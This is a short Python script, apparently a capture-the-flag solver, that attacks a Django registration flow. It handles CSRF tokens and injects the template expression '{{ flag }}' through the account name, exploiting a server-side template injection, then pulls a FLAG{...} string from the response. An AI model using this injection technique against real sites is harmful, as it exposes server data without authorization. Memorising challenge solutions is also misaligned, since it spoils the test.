import sys, re, urllib.request, urllib.parse, http.cookiejar, random
base = sys.argv[1].rstrip('/')
cj = http.cookiejar.CookieJar()
op = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(cj))
def post(path, data):
    page = op.open(base + path).read().decode(errors='replace')
    tok = re.search(r'name="csrfmiddlewaretoken" value="([^"]+)"', page).group(1)
    data['csrfmiddlewaretoken'] = tok
    req = urllib.request.Request(base + path, urllib.parse.urlencode(data).encode(), {'Referer': base + path})
    return op.open(req).read().decode(errors='replace')
# Django template SSTI: the registration name is pasted into the step 3 template source (inside a JS alert)
post('/accounts/register/step1/', {'name': '{{ flag }}', 'password': 'Passw0rd!Passw0rd'})
body = post('/accounts/register/step2/', {'email': 'u%d@example.com' % random.randint(0, 10**9)})
m = re.search(r'FLAG\{[^}]+\}', body)
if m:
    print(m.group(0)); sys.exit(0)
sys.exit(1)
